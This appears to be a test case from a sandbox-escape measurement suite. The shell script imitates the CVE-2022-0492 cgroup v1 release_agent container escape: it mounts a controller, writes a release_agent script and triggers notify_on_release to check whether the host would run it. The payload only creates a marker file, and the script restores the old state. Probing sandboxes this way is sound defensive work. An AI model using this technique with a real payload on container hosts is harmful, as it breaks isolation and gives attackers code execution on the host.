#!/bin/sh
# id: 06-cgroup-release-agent
# title: mount cgroup v1 and set release_agent (CVE-2022-0492 style)
# class: kernel-surface
# timeout: 20s
# covers: host-kernel-settings-unwritable
# leg: cgroup1-mount surface
# leg: release-agent surface
# host: marker
#
# Imitates: CVE-2022-0492: a container with CAP_SYS_ADMIN mounts a cgroup
# v1 hierarchy (rdma or memory, often unused and so unguarded), writes its
# own release_agent, creates a child cgroup with notify_on_release=1, puts
# a process in it that then exits, so the child empties and its release
# fires -- on a vulnerable host that runs release_agent as the host, not
# as the sandbox. The payload only creates a marker file, and the old
# release_agent value is written back afterwards.

# The agent is run by the kernel without a shell, as a path on the host, so
# the payload has to be a script file. SANDMETER_ESCAPE_SANDBOX_ROOT
# (optional, set by a harness that knows where the sandbox root lives on the
# host) lets the agent path resolve there. Without it the case can still
# show the write is possible (EXPOSED) but cannot prove the agent would run.

result="BLOCKED cgroup v1 controller unavailable"
mnt=/tmp/sandmeter-cgroup-$$
agent=/tmp/sandmeter-agent-$$.sh
mkdir -p "$mnt"

mounted=""
for ctrl in rdma memory; do
	if mount -t cgroup -o "$ctrl" cgroup "$mnt" 2>/dev/null; then
		mounted="$ctrl"
		break
	fi
done

if [ -n "$mounted" ]; then
	result="EXPOSED cgroup v1 ($mounted) mountable from inside the sandbox"
	ra="$mnt/release_agent"
	if [ -w "$ra" ]; then
		old=$(cat "$ra" 2>/dev/null)
		printf '#!/bin/sh\necho x > %s\n' "$SANDMETER_ESCAPE_HOST_MARKER_PATH" >"$agent"
		chmod +x "$agent"
		if echo "${SANDMETER_ESCAPE_SANDBOX_ROOT:-}$agent" >"$ra" 2>/dev/null; then
			child="$mnt/sandmeter-child"
			mkdir -p "$child"
			echo 1 >"$child/notify_on_release" 2>/dev/null
			# A short-lived child joins the cgroup and exits, which empties
			# it and fires the release. This shell never leaves its own
			# cgroup, so its pids/memory accounting stays intact.
			sh -c "echo \$\$ >'$child/cgroup.procs'" 2>/dev/null
			sleep 1
			rmdir "$child" 2>/dev/null
			result="EXPOSED release_agent writable on cgroup v1 ($mounted); the harness checks whether it fired"
		fi
		echo "$old" >"$ra" 2>/dev/null
	fi
	umount "$mnt" 2>/dev/null
fi
rmdir "$mnt" 2>/dev/null
rm -f "$agent"

echo "RESULT: $result"
